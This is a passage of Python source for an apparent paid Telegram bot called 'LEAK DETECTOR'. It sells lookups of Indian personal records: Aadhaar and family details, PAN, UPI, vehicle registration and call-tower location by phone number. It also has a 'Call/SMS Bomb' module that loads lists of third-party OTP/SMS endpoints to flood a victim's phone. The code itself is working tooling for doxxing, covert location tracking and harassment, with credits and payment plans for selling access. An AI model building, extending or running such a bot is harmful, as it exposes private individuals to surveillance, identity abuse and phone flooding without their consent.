    for k in ["hidden","add_words","protected","set_words","specific_set_words","group_only","json_add","prompts"]: d.setdefault(k, {})
    return d
def save_per_button(d): save_json(PER_BUTTON_FILE, d)

def get_button_hidden_fields(b): return load_per_button().get("hidden", {}).get(b, [])
def set_button_hidden_field(b, f):
    d = load_per_button(); d.setdefault("hidden", {}).setdefault(b, [])
    f_clean = f.strip()
    if not f_clean: return
    existing = [x.lower() for x in d["hidden"][b]]
    if f_clean.lower() not in existing:
        d["hidden"][b].append(f_clean)
        save_per_button(d)

def remove_button_hidden_field(b, f):
    d = load_per_button()
    f_clean = f.strip().lower()
    if not f_clean: return False
    btn_hidden = d.get("hidden", {})
    if b in btn_hidden:
        new_list = [x for x in btn_hidden[b] if x.strip().lower() != f_clean]
        if len(new_list) != len(btn_hidden[b]):
            if new_list:
                btn_hidden[b] = new_list
            else:
                btn_hidden.pop(b, None)
            save_per_button(d)
            return True
    return False

def remove_hidden_field_everywhere(field_name):
    target = field_name.strip().lower()
    if not target: return []
    removed_places = []
    # 1. Global hidden fields
    h = load_hidden_fields()
    matched_global = [x for x in h if x.strip().lower() == target]
    if matched_global:
        for m in matched_global:
            h.discard(m)
        save_hidden_fields(h)
        removed_places.append("Global")

    # 2. Per-button hidden fields
    d = load_per_button()
    btn_hidden = d.get("hidden", {})
    pb_modified = False
    for btn, flds in list(btn_hidden.items()):
        new_flds = [x for x in flds if x.strip().lower() != target]
        if len(new_flds) != len(flds):
            pb_modified = True
            disp = LOOKUP_TO_DISPLAY.get(btn, btn) if "LOOKUP_TO_DISPLAY" in globals() else btn
            removed_places.append(f"Button `{disp}`")
            if new_flds:
                btn_hidden[btn] = new_flds
            else:
                btn_hidden.pop(btn, None)
    if pb_modified:
        save_per_button(d)

    return removed_places
def get_button_add_word(b): return load_per_button().get("add_words", {}).get(b, "")
def set_add_word(b, t): d = load_per_button(); d.setdefault("add_words", {})[b] = t; save_per_button(d)
def remove_add_word(b):
    d = load_per_button()
    if b in d.get("add_words", {}): d["add_words"].pop(b); save_per_button(d); return True
    return False
def get_button_protected(b): return load_per_button().get("protected", {}).get(b, [])
def protect_value(b, v):
    d = load_per_button(); d.setdefault("protected", {}).setdefault(b, [])
    vu = v.strip().upper()
    if vu not in d["protected"][b]: d["protected"][b].append(vu)
    save_per_button(d)
def unprotect_value(b, v):
    d = load_per_button(); vu = v.strip().upper()
    if b in d.get("protected", {}) and vu in d["protected"][b]:
        d["protected"][b].remove(vu); save_per_button(d); return True
    return False
def get_button_set_word(b): return load_per_button().get("set_words", {}).get(b, "")
def set_set_word(b, t): d = load_per_button(); d.setdefault("set_words", {})[b] = t; save_per_button(d)
def remove_set_word(b):
    d = load_per_button()
    if b in d.get("set_words", {}): d["set_words"].pop(b); save_per_button(d); return True
    return False
def remove_all_set_words(): d = load_per_button(); d["set_words"] = {}; save_per_button(d)
def get_specific_set_word(b, v):
    d = load_per_button(); return d.get("specific_set_words", {}).get(b, {}).get(v.strip().upper(), "")
def add_specific_set_word(b, v, m):
    d = load_per_button(); d.setdefault("specific_set_words", {}).setdefault(b, {})
    d["specific_set_words"][b][v.strip().upper()] = m; save_per_button(d)
def remove_specific_set_word(b, v):
    d = load_per_button(); vu = v.strip().upper()
    if b in d.get("specific_set_words", {}) and vu in d["specific_set_words"][b]:
        d["specific_set_words"][b].pop(vu); save_per_button(d); return True
    return False
def remove_all_specific_set_words(b=None):
    d = load_per_button()
    if b: d.setdefault("specific_set_words", {})[b] = {}
    else: d["specific_set_words"] = {}
    save_per_button(d)
def is_group_only(b): return load_per_button().get("group_only", {}).get(b, False)
def set_group_only(b, v): d = load_per_button(); d.setdefault("group_only", {})[b] = v; save_per_button(d)
def get_json_add(b):
    d = load_per_button(); base = dict(d.get("json_add", {}).get("__global__", {})); base.update(d.get("json_add", {}).get(b, {})); return base
def set_json_add(b, k, v):
    d = load_per_button(); d.setdefault("json_add", {}).setdefault(b, {}); d["json_add"][b][k] = v; save_per_button(d)
def remove_json_add(b, k):
    d = load_per_button()
    if b in d.get("json_add", {}) and k in d["json_add"][b]: d["json_add"][b].pop(k); save_per_button(d); return True
    return False

DEFAULT_PROMPTS = {
    "phone": (
        "📱 *PHONE LOOKUP*\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "🎯 *Input:* Mobile number (10 digits or with 91)\n"
        "📝 *Examples:* `6264521406` or `916264521406`\n"
        "⚙️ Prefix `91` is auto-handled\n\n"
        "✍️ _Send the number now (or type /cancel):_"
    ),
    "hi_tek": (
        "⚡ *HI-TEK LOOKUP*\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "🎯 *Input:* Mobile number (10 digits or with 91)\n"
        "📝 *Examples:* `6264521406` or `916264521406`\n"
        "⚙️ Prefix `91` is auto-handled\n\n"
        "✍️ _Send the number now (or type /cancel):_"
    ),
    "aadhar": (
        "🆔 *AADHAAR INFO*\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "🎯 *Input:* 12-digit Aadhaar number\n"
        "📝 *Example:* `123456789012`\n\n"
        "✍️ _Send now (or type /cancel):_"
    ),
    "aadhar_to_pan": (
        "🔄 *AADHAR TO PAN*\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "🎯 *Input:* 12-digit Aadhaar number\n"
        "📝 *Example:* `887396570833`\n\n"
        "✍️ _Send now (or type /cancel):_"
    ),
    "pan": (
        "💳 *PAN CARD INFO*\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "🎯 *Input:* 10-character PAN number\n"
        "📝 *Example:* `ABCDE1234F`\n\n"
        "✍️ _Send now (or type /cancel):_"
    ),
    "vehicle": (
        "🚗 *VEHICLE RC INFO*\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "🎯 *Input:* Vehicle registration number\n"
        "📝 *Example:* `HR26BT2009`\n\n"
        "✍️ _Send now (or type /cancel):_"
    ),
    "vehicle2": (
        "🔍 *OSINT SEARCH*\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "🎯 *Input:* Phone, Email, Username, or Query\n"
        "📝 *Examples:* `919950076249` • `9950076249` • `user@mail.com`\n"
        "⚙️ 10-digit numbers auto-checked with `91` prefix\n\n"
        "✍️ _Send your query now (or type /cancel):_"
    ),
    "upi": (
        "💸 *UPI INFO*\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "🎯 *Input:* Mobile Number OR UPI ID (VPA)\n"
        "📝 *Examples:* `6264521406` or `user@upi`\n"
        "⚙️ Prefix `91` is auto-handled for numbers\n\n"
        "✍️ _Send now (or type /cancel):_"
    ),
    "tg": (
        "✈️ *TELEGRAM OSINT*\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "🎯 *Input:* Numeric ID or Username\n"
        "📝 *Examples:* `5227406810` or `@username`\n\n"
        "✍️ _Send now (or type /cancel):_"
    ),
    "ip": (
        "🌍 *IP INFO*\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "🎯 *Input:* IP address or domain\n"
        "📝 *Example:* `8.8.8.8`\n\n"
        "✍️ _Send now (or type /cancel):_"
    ),
    "pak": (
        "🇵🇰 *PAK NUMBER INFO*\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "🎯 *Input:* Pakistan mobile number\n"
        "📝 *Example:* `03359736848`\n\n"
        "✍️ _Send now (or type /cancel):_"
    ),
    "family": (
        "👨‍👩‍👧 *FAMILY INFO*\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "🎯 *Input:* 12-digit Aadhaar Number\n"
        "📝 *Example:* `307049535312`\n\n"
        "✍️ _Send now (or type /cancel):_"
    ),
    "instagram": (
        "📸 *INSTAGRAM INFO*\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "🎯 *Input:* Username (without @)\n"
        "📝 *Example:* `katrinakaif`\n\n"
        "✍️ _Send now (or type /cancel):_"
    ),
    "gst": (
        "🏢 *GST INFO*\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "🎯 *Input:* 15-character GSTIN\n"
        "📝 *Example:* `09AAYFK4129N1ZF`\n\n"
        "✍️ _Send now (or type /cancel):_"
    ),
    "pan_to_gst": (
        "🧾 *PAN TO GST*\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "🎯 *Input:* 10-character PAN number\n"
        "📝 *Example:* `AAYFK4129N`\n\n"
        "✍️ _Send now (or type /cancel):_"
    ),
    "ifsc": (
        "🏦 *IFSC LOOKUP*\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "🎯 *Input:* 11-character IFSC code\n"
        "📝 *Example:* `SBIN0001234`\n\n"
        "✍️ _Send now (or type /cancel):_"
    ),
    "tower": (
        "📡 *CALL TOWER LOCATION*\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "🎯 *Input:* Mobile number\n"
        "📝 *Examples:* `9826XXXXXX` or `919826XXXXXX`\n"
        "⚙️ Prefix `91` is auto-handled\n\n"
        "✍️ _Send now (or type /cancel):_"
    ),
    "rc_pdf": (
        "📄 *RC TO PDF / IMAGE*\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "🎯 *Input:* RC number (without spaces)\n"
        "📝 *Example:* `MH12DE1433`\n"
        "📥 Instant PDF/Image download buttons\n\n"
        "✍️ _Send now (or type /cancel):_"
    ),
    "pincode": (
        "📮 *PINCODE INFO*\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "🎯 *Input:* 6-digit Indian Pincode\n"
        "📝 *Example:* `110001`\n\n"
        "✍️ _Send now (or type /cancel):_"
    ),
}
def get_button_prompt(b): return load_per_button().get("prompts", {}).get(b, DEFAULT_PROMPTS.get(b, "📝 Send the required input:"))
def set_button_prompt(b, p): d = load_per_button(); d.setdefault("prompts", {})[b] = p; save_per_button(d)

def is_admin(user_id): return user_id in ADMIN_IDS or user_id in load_extra_admins()
def build_api_url(t, inp):
    enc = quote(str(inp).strip(), safe="@._-:")
    placeholders = (
        "{}", "{input}", "{phone}", "{mobile}", "{num}", "{number}",
        "{aadhar}", "{aadhaar}", "{ifsc}", "{pan}", "{upi}", "{rc}", "{vehicle}",
        "{query}", "{q}", "{keyword}", "{gst}", "{gstin}", "{pincode}", "{pin}",
        "{username}", "{user}", "{handle}", "{id}", "{ip}", "{domain}",
        "{email}", "{name}", "{code}", "{value}", "{search}", "{text}", "{target}", "{term}",
    )
    for ph in placeholders:
        if ph in t:
            return t.replace(ph, enc)
    # Generic fallback for any other single-word {placeholder}
    if re.search(r'\{[a-zA-Z_][a-zA-Z0-9_]*\}', t):
        return re.sub(r'\{[a-zA-Z_][a-zA-Z0-9_]*\}', lambda _: enc, t, count=1)
    tr = t.rstrip()
    if tr.endswith(('=', '&', '?/')): return tr + enc
    if re.search(r'[?&][^=&]+=$', tr): return tr + enc
    # Trailing path slash (e.g. https://example.com/api/lookup/)
    if tr.endswith('/') and '?' not in tr and re.match(r'^https?://[^/]+/.+/$', tr):
        return tr + enc
    return t

def track_user(user):
    with _cache_lock:
        users = load_all_users(); uid = str(user.id); is_new = uid not in users
        old = users.get(uid, {}) if isinstance(users.get(uid), dict) else {}
        now_iso = now_ist().isoformat()
        users[uid] = {
            "name": user.first_name or old.get("name") or "",
            "last_name": user.last_name or old.get("last_name") or "",
            "username": user.username or old.get("username") or "N/A",
            "full_name": user.full_name or old.get("full_name") or "Unknown",
            "chat_id": user.id,
            "first_seen": old.get("first_seen", now_iso),
            "last_seen": now_iso,
        }
        save_all_users(users)
    if is_new:
        apply_global_credit_to_new_user(user.id)

def get_user_data(user_id, name=None):
    data = load_data(); uid = str(user_id)
    if uid not in data:
        default_credits = get_default_credits()
        data[uid] = {"name": name or "Unknown", "bomb_credits": default_credits, "username": None, "signup_credits_given": True, "signup_at": now_ist().isoformat()}
        save_data(data)
    elif name and data[uid].get("name") != name:
        data[uid]["name"] = name; save_data(data)
    if "bomb_credits" not in data[uid]:
        data[uid]["bomb_credits"] = 0; save_data(data)
    return data[uid]

def add_credits(user_id, amount):
    data = load_data(); uid = str(user_id)
    if uid not in data: data[uid] = {"name": "Unknown", "bomb_credits": 0, "username": None}
    data[uid]["bomb_credits"] = max(0, data[uid].get("bomb_credits", 0) + amount); save_data(data)
    p = load_pending(); p.discard(int(user_id)); save_pending(p)
    remove_premium_pending(user_id)

def remove_credits(user_id, amount=None):
    data = load_data(); uid = str(user_id)
    if uid in data:
        if amount is None: data[uid]["bomb_credits"] = 0
        else: data[uid]["bomb_credits"] = max(0, data[uid].get("bomb_credits", 0) - amount)
        save_data(data)
    if amount is None:
        a = load_approvals()
        if uid not in a or not a[uid].get("approved"):
            ap = load_approved()
            if int(user_id) in ap:
                ap.discard(int(user_id)); save_approved(ap)

def get_credits(user_id): return load_data().get(str(user_id), {}).get("bomb_credits", 0)

def log_query(user_id, name, query_type, query_input):
    log = load_query_log()
    log.append({"timestamp": now_ist().isoformat(), "user_id": user_id, "name": name or "Unknown", "type": query_type, "query": query_input})
    save_query_log(log)

# ==================== BOMB PARSER ====================
def parse_bomb_api_line(line):
    line = line.strip()
    if not line or line.startswith("#"): return None
    um = re.search(r'(https?://[^\s|,\t;]+)', line)
    if not um: return None
    url = um.group(1).rstrip(",;|")
    before = line[:um.start()].strip(" |,;-\t:")
    name = before if before else re.search(r'https?://([^/]+)', url).group(1)[:40]
    after = line[um.end():].strip(" |,;-\t:")
    method = "POST"; headers = {}; data = None
    if after:
        for p in [p.strip() for p in re.split(r'[|,\t]', after) if p.strip()]:
            pu = p.upper()
            if pu in ("GET", "POST", "PUT", "PATCH", "DELETE", "HEAD", "OPTIONS"): method = pu
            elif p.startswith("{") or p.startswith("["):
                try:
                    parsed = json.loads(p)
                    if isinstance(parsed, dict):
                        if "{phone}" in p or "phone" in str(parsed).lower():
                            if data is None: data = p
                        elif not headers: headers = parsed
                        else: data = p
                except Exception:
                    if "{phone}" in p and data is None: data = p
    if data is None: data = '{"phone":"{phone}"}'
    return {"name": name.strip()[:60] or "Custom API", "url": url.strip(), "method": method, "headers": headers if headers else {}, "data": data}

def add_bomb_apis_from_text(text):
    existing = load_custom_bomb_apis(); names = {a["name"] for a in existing}; urls = {a["url"] for a in existing}
    added = 0; skipped = 0; invalid = 0; new_apis = []
    for line in text.split("\n"):
        line = line.strip()
        if not line or line.startswith("#"): continue
        p = parse_bomb_api_line(line)
        if not p: invalid += 1; continue
        if p["name"] in names or p["url"] in urls: skipped += 1; continue
        existing.append(p); new_apis.append(p); names.add(p["name"]); urls.add(p["url"]); added += 1
    save_custom_bomb_apis(existing)
    return {"added": added, "skipped": skipped, "invalid": invalid, "list": new_apis}

def get_all_bomb_apis():
    apis = list(BOMB_APIS)
    for c in load_custom_bomb_apis():
        def _mk(ds):
            def _f(phone):
                if ds is None: return None
                return ds.replace("{phone}", phone) if isinstance(ds, str) else ds
            return _f
        apis.append({"name": c.get("name", "Custom"), "url": c["url"], "method": c.get("method", "POST"), "headers": c.get("headers", {}), "data": _mk(c.get("data"))})
    return apis

# ==================== REPLY ====================
async def safe_reply_html(update, text, reply_markup=None):
    try:
        return await update.message.reply_text(text, reply_markup=reply_markup, parse_mode="HTML", disable_web_page_preview=True)
    except Exception:
        plain = re.sub(r'<[^>]+>', '', text)
        plain = html.unescape(plain)
        return await update.message.reply_text(plain, reply_markup=reply_markup, disable_web_page_preview=True)

async def safe_edit_html(message, text, reply_markup=None):
    try:
        return await message.edit_text(text, reply_markup=reply_markup, parse_mode="HTML", disable_web_page_preview=True)
    except Exception:
        plain = re.sub(r'<[^>]+>', '', text)
        plain = html.unescape(plain)
        return await message.edit_text(plain, reply_markup=reply_markup, disable_web_page_preview=True)

async def reply_message(update, context, text, reply_markup=None, parse_mode="Markdown", include_user_tag=True):
    if include_user_tag:
        user = update.effective_user
        safe_name = html.escape(user.first_name or "Operator")
        if parse_mode == "HTML":
            formatted_text = (
                f"🔍 <b>LEAK DETECTOR</b>\n"
                f"👤 <b>Operator:</b> <a href=\"tg://user?id={user.id}\">{safe_name}</a>\n"
                f"━━━━━━━━━━━━━━━━━━━━\n\n{text}"
            )
        else:
            op_name = (user.first_name or "Operator").replace("_", " ").replace("*", "").replace("`", "").replace("[", "").replace("]", "")
            formatted_text = f"🔍 *LEAK DETECTOR*\n👤 *Operator:* [{op_name}](tg://user?id={user.id})\n━━━━━━━━━━━━━━━━━━━━\n\n{text}"
    else:
        formatted_text = text
    try:
        return await update.message.reply_text(formatted_text, reply_markup=reply_markup, parse_mode=parse_mode, disable_web_page_preview=True)
    except Exception:
        plain = formatted_text.replace("**", "").replace("*", "").replace("`", "")
        if parse_mode == "HTML":
            plain = html.unescape(re.sub(r'<[^>]+>', '', formatted_text))
        return await update.message.reply_text(plain, reply_markup=reply_markup, disable_web_page_preview=True)

async def send_simple(update, text, parse_mode="Markdown"):
    try:
        return await update.message.reply_text(text, parse_mode=parse_mode, disable_web_page_preview=True)
    except Exception:
        plain = text.replace("**", "").replace("*", "").replace("`", "")
        if parse_mode == "HTML":
            plain = html.unescape(re.sub(r'<[^>]+>', '', text))
        return await update.message.reply_text(plain, disable_web_page_preview=True)

def _normalize_fj_chat_id(raw):
    s = str(raw).strip()
    if s.startswith(("https://t.me/", "http://t.me/", "t.me/", "telegram.me/", "https://telegram.me/", "http://telegram.me/")):
        s_full = s if s.startswith("http") else "https://" + s
        slug = re.split(r'(?:t|telegram)\.me/', s_full, maxsplit=1)[1].split("?", 1)[0].split("#", 1)[0].strip("/")
        if slug and not slug.startswith("+") and not slug.lower().startswith("joinchat/") and "/" not in slug:
            return "@" + slug
    if s.startswith("@"):
        return s
    try:
        return int(s)
    except (ValueError, TypeError):
        if re.fullmatch(r'[A-Za-z][A-Za-z0-9_]{3,}', s):
            return "@" + s
        return s

async def _resolve_and_check_member(bot, chat_id, user_id, link=None):
    cid = _normalize_fj_chat_id(chat_id)
    candidates = [cid]
    if isinstance(cid, int) and cid > 0:
        candidates.append(int(f"-100{cid}"))
    elif isinstance(cid, int) and cid < 0 and not str(cid).startswith("-100"):
        candidates.append(int(f"-100{abs(cid)}"))
    if link:
        slug = _link_public_slug(link)
        if slug:
            at_slug = "@" + slug
            if not any(str(c).lower() == at_slug.lower() for c in candidates):
                candidates.append(at_slug)
    last_err = None
    for cand in candidates:
        try:
            m = await bot.get_chat_member(chat_id=cand, user_id=user_id)
            resolved = cand
            # When a fallback candidate worked (different from original), fetch canonical numeric ID
            if str(cand) != str(cid):
                try:
                    chat = await bot.get_chat(cand)
                    if getattr(chat, "id", None) is not None:
                        resolved = chat.id
                except Exception:
                    pass
            return m, resolved, None
        except Exception as e:
            last_err = e
    return None, cid, last_err

def _normalize_fj_link(raw_link):
    link = str(raw_link or "").strip()
    if link.startswith(("t.me/", "telegram.me/")):
        link = "https://" + link
    elif link.startswith("@") and len(link) > 1:
        link = "https://t.me/" + link[1:]
    return link

def _extract_member_status(member):
    if member is None:
        return "none"
    raw = getattr(member, "status", "")
    val = getattr(raw, "value", raw)
    return str(val).strip().lower().split(".")[-1]

def _is_chat_member_joined(member):
    if member is None:
        return False
    st = _extract_member_status(member)
    if st in ("member", "administrator", "creator"):
        return True
    if st == "restricted":
        return bool(getattr(member, "is_member", False))
    return False

def _link_public_slug(link):
    s = _normalize_fj_link(link)
    m = re.match(r'^https?://(?:t|telegram)\.me/([^/?#]+)', s, re.IGNORECASE)
    if not m:
        return None
    slug = m.group(1).strip()
    if slug.startswith("+") or slug.lower() in ("joinchat", "c", "s", "addlist"):
        return None
    return slug.lower()

async def _diagnose_fj_channel(bot, ch, test_user_id=None):
    raw_cid = ch.get("chat_id", "")
    link = _normalize_fj_link(ch.get("link", ""))
    lines = [
        f"• <b>{html.escape(str(ch.get('name', 'Channel')))}</b>",
        f"  🆔 <code>{html.escape(str(raw_cid))}</code>",
        f"  🔗 {html.escape(link)}",
    ]
    m_bot, resolved_cid, err = await _resolve_and_check_member(bot, raw_cid, bot.id, link=link)
    if err is not None:
        lines.append(f"  ❌ Bot check error: <i>{html.escape(str(err)[:120])}</i>")
    else:
        bst = _extract_member_status(m_bot)
        if bst in ("administrator", "creator"):
            lines.append(f"  ✅ Bot status: <code>{html.escape(bst)}</code>")
        else:
            lines.append(f"  ⚠️ Bot status: <code>{html.escape(bst)}</code> (Make Admin!)")
        try:
            chat = await bot.get_chat(resolved_cid)
            title = getattr(chat, "title", "") or ""
            uname = getattr(chat, "username", "") or ""
            real_id = getattr(chat, "id", resolved_cid)
            extra = f" (@{html.escape(uname)})" if uname else ""
            lines.append(f"  📢 Actual chat: <b>{html.escape(title)}</b>{extra} [<code>{html.escape(str(real_id))}</code>]")
            slug = _link_public_slug(link)
            if slug and uname and slug != uname.lower():
                lines.append(f"  🚨 <b>MISMATCH!</b> Link points to <code>@{html.escape(slug)}</code> but Chat ID is <code>@{html.escape(uname)}</code>!")
        except Exception as ce:
            lines.append(f"  ⚠️ get_chat error: <i>{html.escape(str(ce)[:100])}</i>")
    if test_user_id is not None:
        m_u, _, u_err = await _resolve_and_check_member(bot, raw_cid, test_user_id, link=link)
        if u_err is not None:
            lines.append(f"  ❌ User <code>{test_user_id}</code> error: <i>{html.escape(str(u_err)[:120])}</i>")
        else:
            ust = _extract_member_status(m_u)
            is_mem = getattr(m_u, "is_member", None)
            joined = _is_chat_member_joined(m_u)
            mem_info = f", is_member={is_mem}" if is_mem is not None else ""
            lines.append(f"  {'✅' if joined else '❌'} User <code>{test_user_id}</code>: <code>{html.escape(ust)}</code>{mem_info}")
    return "\n".join(lines)

async def check_force_join_detailed(user_id, context):
    joins = load_force_joins()
    if not joins:
        return True, [], []
    missing = []
    errors = []
    updated = False
    for ch in joins:
        raw_cid = ch.get("chat_id", "")
        link = ch.get("link", "")
        m, resolved_cid, err = await _resolve_and_check_member(context.bot, raw_cid, user_id, link=link)
        if err is not None:
            logger.error(f"force_join check failed | channel={ch.get('name')} | chat_id={raw_cid} | link={link} | user={user_id} | err={err}")
            errors.append((ch, str(err)))
            continue
        # Self-heal chat_id when -100 prefix or public link fallback resolved canonical ID
        if str(resolved_cid) != str(raw_cid):
            logger.info(f"force_join self-healed chat_id | channel={ch.get('name')} | old={raw_cid} | new={resolved_cid}")
            ch["chat_id"] = resolved_cid
            updated = True
        if not _is_chat_member_joined(m):
            ust = _extract_member_status(m)
            is_mem = getattr(m, "is_member", None)
            logger.info(f"force_join user not joined | channel={ch.get('name')} | chat_id={resolved_cid} | user={user_id} | status={ust} | is_member={is_mem}")
            missing.append(ch)
    if updated:
        save_force_joins(joins)
    ok = (not missing) and (not errors)
    return ok, missing, errors

async def check_force_join(user_id, context):
    ok, _, _ = await check_force_join_detailed(user_id, context)
    return ok

def force_join_keyboard(channels=None):
    items = channels if channels is not None else load_force_joins()
    kb = []
    for ch in items:
        link = _normalize_fj_link(ch.get("link", ""))
        name = str(ch.get("name", "Channel")).strip() or "Channel"
        if link.startswith(("http://", "https://", "tg://")):
            kb.append([InlineKeyboardButton(f"➡️ Join {name}", url=link)])
    kb.append([InlineKeyboardButton("✅ Verify", callback_data="verify_join")])
    return InlineKeyboardMarkup(kb)

async def enforce_force_join_message(update, context, heading="Verification Required!"):
    user = update.effective_user
    if not user or is_admin(user.id):
        return True
    fj_ok, fj_missing, fj_errors = await check_force_join_detailed(user.id, context)
    if fj_ok:
        return True
    if fj_missing:
        clear_user_pending_actions(context)
        names = "\n".join(f"• <b>{html.escape(str(ch.get('name', 'Channel')))}</b>" for ch in fj_missing)
        txt = (
            f"⚠️ <b>{html.escape(heading)}</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"Please join the required channel(s) below to continue:\n\n"
            f"{names}\n\n"
            f"👇 <i>After joining, tap <b>✅ Verify</b>.</i>"
        )
        await safe_reply_html(update, txt, reply_markup=force_join_keyboard(fj_missing))
    else:
        if fj_errors:
            await _notify_admins_fj_error(context, fj_errors)
        err_chs = [ch for ch, _ in fj_errors] if fj_errors else None
        kb = force_join_keyboard(err_chs) if err_chs else None
        await safe_reply_html(
            update,
            "⚠️ <b>Channel verification is temporarily unavailable.</b>\n"
            "<i>Admin has been notified. Please make sure you joined the channel below and try again.</i>",
            reply_markup=kb
        )
    return False

async def enforce_force_join_callback(q, context):
    uid = q.from_user.id
    if is_admin(uid):
        return True
    fj_ok, fj_missing, fj_errors = await check_force_join_detailed(uid, context)
    if fj_ok:
        return True
    if fj_missing:
        clear_user_pending_actions(context)
        names = ", ".join(str(ch.get("name", "Channel")) for ch in fj_missing[:4])
        await q.answer(f"❌ Please join first:\n{names}", show_alert=True)
        try:
            await context.bot.send_message(
                chat_id=q.message.chat_id,
                text=(
                    "⚠️ <b>Join Required!</b>\n"
                    "━━━━━━━━━━━━━━━━━━━━\n"
                    "You left the required channel(s). Rejoin below and tap <b>✅ Verify</b>:"
                ),
                parse_mode="HTML",
                reply_markup=force_join_keyboard(fj_missing),
            )
        except Exception:
            pass
    else:
        if fj_errors:
            await _notify_admins_fj_error(context, fj_errors)
        await q.answer("⚠️ Could not verify channel membership right now. Admin has been notified.", show_alert=True)
    return False

def build_features_list():
    hidden = load_hidden_buttons()
    legacy_hidden_map = {
        "⚡ Hi-Tek Lookup": "📱 Hi Tek",
        "🔍 Osint Search": "Advanced Osint Search",
        "📡 Call Tower": "📡 Call Tower Lookup",
        "🆔 Aadhaar Info": "🆔 Aadhar",
        "💳 PAN Card Info": "💳 PAN Lookup",
        "💸 UPI Info": "💳 UPI Lookup",
        "🏢 GST Info": "🏢 GST Lookup",
        "🧾 PAN to GST": "📄 PAN to GST",
        "🚗 Vehicle Info": "🚗 Vehicle Lookup",
        "📸 Instagram Info": "📸 Instagram Lookup",
        "✈️ Telegram OSINT": "🕵️ Telegram ID Lookup",
        "🌍 IP Info": "🌍 IP Lookup",
        "👨‍👩‍👧 Family Info": "👨‍👩‍👧 Family Lookup",
        "🇵🇰 Pak Number": "🇵🇰 Pak Lookup",
    }
    def _visible(btn):
        return btn not in hidden and legacy_hidden_map.get(btn) not in hidden

    featured_map = [
        ("🔍 Osint Search", "🔍 Osint Search"),
        ("💣 Call/SMS Bomb", "💣 Call/SMS Bomb"),
    ]
    standard_map = [
        ("📱 Phone Lookup", "📱 Phone Lookup"),
        ("⚡ Hi-Tek Lookup", "⚡ Hi-Tek Lookup"),
        ("🆔 Aadhaar Info", "🆔 Aadhaar Info"),
        ("🔄 Aadhar To Pan", "🔄 Aadhar To Pan"),
        ("💳 PAN Card Info", "💳 PAN Card Info"),
        ("🏦 IFSC Lookup", "🏦 IFSC Lookup"),
        ("💸 UPI Info", "💸 UPI Info"),
        ("🏢 GST Info", "🏢 GST Info"),
        ("🧾 PAN to GST", "🧾 PAN to GST"),
        ("🚗 Vehicle Info", "🚗 Vehicle Info"),
        ("📄 RC to PDF", "📄 RC to PDF / Image"),
        ("📸 Instagram Info", "📸 Instagram Info"),
        ("✈️ Telegram OSINT", "✈️ Telegram OSINT"),
        ("🌍 IP Info", "🌍 IP Info"),
        ("📡 Call Tower", "📡 Call Tower"),
        ("👨‍👩‍👧 Family Info", "👨‍👩‍👧 Family Info"),
        ("🇵🇰 Pak Number", "🇵🇰 Pak Number Info"),
    ]
    sections = []
    feat_lines = [f"• {label}" for btn, label in featured_map if _visible(btn)]
    if feat_lines:
        sections.append("⭐ SPECIAL TOOLS\n" + "\n".join(feat_lines))
    std_lines = [f"• {label}" for btn, label in standard_map if _visible(btn)]
    for n in load_custom_buttons().keys():
        if n not in hidden: std_lines.append(f"• ⚙️ {n}")
    for n in load_link_buttons().keys():
        if n not in hidden: std_lines.append(f"• 🔗 {n}")
    if std_lines:
        sections.append("📦 LOOKUP MODULES\n" + "\n".join(std_lines))
    return "\n\n".join(sections)

def build_payment_message():
    pay = load_payment()
    if not pay.get("enabled"): return ""
    methods = pay.get("methods", []); plans = pay.get("premium_plans", [])
    if not methods and not plans: return ""
    parts = ["━━━━━━━━━━━━━━━━━━━━━━", "💰 **PAYMENT OPTIONS** 💰", "━━━━━━━━━━━━━━━━━━━━━━"]
    if pay.get("text", "").strip(): parts.append(pay["text"].strip())
    if methods:
        parts.append("\n💳 **PAYMENT METHODS:**")
        for m in methods:
            line = f"\n{m.get('emoji','💰')} **{m.get('name','')}:** `{m.get('value','')}`"
            if m.get('note'): line += f"\n   📝 _{m['note']}_"
            parts.append(line)
    if plans:
        parts.append("\n━━━━━━━━━━━━━━━━━━━━━━")
        parts.append("⭐ **PREMIUM PLANS** ⭐")
        parts.append("━━━━━━━━━━━━━━━━━━━━━━")
        for p in plans:
            parts.append(f"\n📅 **{p.get('label','')}** – ₹`{p.get('price','0')}`")
            if p.get('note'): parts.append(f"   _{p['note']}_")
    return "\n".join(parts)

def _build_redeem_menu_view():
    """Helper: return (text, keyboard) for redeem menu (image-style)."""
    codes = load_redeem_codes()
    txt = "🎁 **Redeem Codes**\n\n"
    txt += f"**Total:** {len(codes)}\n\n"
    if not codes:
        txt += "_No codes yet. Tap GENERATE to create one._"
    else:
        for code, info in codes.items():
            used = len(info.get("used_by", []))
            mx = info.get("max_users", 0)
            credits = info.get("credits", 0)
            left = max(0, mx - used)
            icon = "✅" if left > 0 else "❌"
            created = info.get("created_at", "")
            time_str = ""
            try:
                dt = datetime.fromisoformat(created)
                time_str = dt.astimezone(IST).strftime("%H:%M")
            except: pass
            txt += f"{icon} `{code}` — {credits}c ({left} left) {time_str}\n"
    kb = [
        [InlineKeyboardButton("GENERATE", callback_data="admin_redeem_create")],
        [InlineKeyboardButton("DELETE", callback_data="admin_redeem_delete_menu")],
        [InlineKeyboardButton("BACK", callback_data="admin_back")]
    ]
    return txt, InlineKeyboardMarkup(kb)

# ==================== KEYBOARDS ====================
def build_main_buttons(user_id):
    hidden = load_hidden_buttons()
    buttons = [
        # ── Featured full-width button ──
        ["🔍 Osint Search"],
        # ── Lookup modules ──
